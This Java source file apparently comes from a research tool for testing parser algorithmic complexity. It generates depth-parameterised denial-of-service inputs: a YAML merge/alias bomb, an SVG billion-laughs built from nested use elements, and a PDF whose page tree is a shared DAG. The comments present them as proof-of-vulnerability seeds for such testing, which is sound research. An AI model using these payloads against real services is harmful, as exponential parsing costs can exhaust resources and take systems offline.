package io.github.ssc_fort.ttt.gen;

import java.io.ByteArrayOutputStream;
import java.nio.charset.StandardCharsets;

/**
 * Depth-parameterised payload generators {@code g(n)} (docs/AUTOMATION_STRATEGY.md §4) — the Java
 * counterparts of {@code tools/gen_payloads.py}. Each builds a valid input whose many-to-many
 * nesting depth is {@code n}, so a metamorphic sweep can vary {@code n} and watch the cost curve.
 *
 * <p>These are the seeds a PoV test feeds to the vulnerable library, and the "hypotheses" the
 * automation loop synthesises from the TTT analysis (recursion construct + sharing mechanism).
 */
public final class Generators {

    private Generators() {}

    /** YAML merge-key/alias bomb (paper Listing 1.4): resolving the {@code <<} merges is 2^n. */
    public static byte[] snakeYamlMergeBomb(int depth) {
        StringBuilder sb = new StringBuilder();
        sb.append("# generated YAML merge/alias bomb, depth ").append(depth).append('\n');
        sb.append("a").append(depth).append(": &a").append(depth).append(" {k: v}\n");
        for (int i = depth - 1; i >= 0; i--) {
            sb.append("a").append(i).append(": &a").append(i).append('\n');
            sb.append("  <<: [*a").append(i + 1).append(", *a").append(i + 1).append("]\n");
            sb.append("  k").append(i).append(": v\n");
        }
        sb.append("boom:\n  <<: [*a0, *a0]\n");
        return sb.toString().getBytes(StandardCharsets.UTF_8);
    }

    /** SVG billion-laughs via nested {@code <g>}/{@code <use>} (paper Listing 1.2): 2^n nodes. */
    public static byte[] svgBillionLaughs(int depth) {
        StringBuilder sb = new StringBuilder();
        sb.append("<?xml version=\"1.0\" encoding=\"UTF-8\"?>\n");
        sb.append("<svg xmlns=\"http://www.w3.org/2000/svg\" ")
          .append("xmlns:xlink=\"http://www.w3.org/1999/xlink\" width=\"100\" height=\"100\">\n");
        sb.append("  <rect id=\"t").append(depth).append("a\" width=\"1\" height=\"1\"/>\n");
        sb.append("  <rect id=\"t").append(depth).append("b\" width=\"1\" height=\"1\"/>\n");
        for (int i = depth - 1; i >= 0; i--) {
            for (String tag : new String[]{"a", "b"}) {
                sb.append("  <g id=\"t").append(i).append(tag).append("\">\n");
                sb.append("    <use xlink:href=\"#t").append(i + 1).append("a\"/>\n");
                sb.append("    <use xlink:href=\"#t").append(i + 1).append("b\"/>\n");
                sb.append("  </g>\n");
            }
        }
        sb.append("  <use xlink:href=\"#t0a\"/>\n  <use xlink:href=\"#t0b\"/>\n</svg>\n");
        return sb.toString().getBytes(StandardCharsets.UTF_8);
    }

    /**
     * PDF whose Pages tree is a many-to-many DAG: each interior node lists the same two deeper
     * nodes as Kids, so a recursive Page-Tree walk does 2^n work. Emitted with a valid xref.
     */
    public static byte[] pdfPageTreeBomb(int depth) {
        // object bodies keyed by id
        java.util.Map<Integer, byte[]> objs = new java.util.TreeMap<>();
        objs.put(1, bytes("<< /Type /Catalog /Pages 2 0 R >>"));
        int leaf = 3;
        objs.put(leaf, bytes("<< /Type /Page /Parent 2 0 R /MediaBox [0 0 10 10] >>"));
        int next = 4;
        int[] level = {leaf, leaf};
        for (int d = 0; d < depth; d++) {
            int a = next, b = next + 1;
            next += 2;
            byte[] node = bytes("<< /Type /Pages /Kids [ " + level[0] + " 0 R " + level[1]
                    + " 0 R ] /Count 2 >>");
            objs.put(a, node);
            objs.put(b, node);
            level = new int[]{a, b};
        }
        objs.put(2, bytes("<< /Type /Pages /Kids [ " + level[0] + " 0 R " + level[1]
                + " 0 R ] /Count 2 >>"));

        int maxId = 0;
        for (int id : objs.keySet()) maxId = Math.max(maxId, id);

        ByteArrayOutputStream out = new ByteArrayOutputStream();
        write(out, "%PDF-1.5\n%âãÏÓ\n");
        int[] offsets = new int[maxId + 1];
        for (int id = 1; id <= maxId; id++) {
            byte[] body = objs.get(id);
            if (body == null) continue;
            offsets[id] = out.size();
            write(out, id + " 0 obj\n");
            out.writeBytes(body);
            write(out, "\nendobj\n");
        }
        int xref = out.size();
        write(out, "xref\n0 " + (maxId + 1) + "\n");
        write(out, "0000000000 65535 f \n");
        for (int id = 1; id <= maxId; id++) {
            write(out, offsets[id] != 0 || id == 1
                    ? String.format("%010d 00000 n \n", offsets[id])
                    : "0000000000 65535 f \n");
        }
        write(out, "trailer\n<< /Size " + (maxId + 1) + " /Root 1 0 R >>\n");
        write(out, "startxref\n" + xref + "\n%%EOF\n");
        return out.toByteArray();
    }

    private static byte[] bytes(String s) { return s.getBytes(StandardCharsets.ISO_8859_1); }
    private static void write(ByteArrayOutputStream o, String s) {
        byte[] b = s.getBytes(StandardCharsets.ISO_8859_1);
        o.writeBytes(b);
    }
}
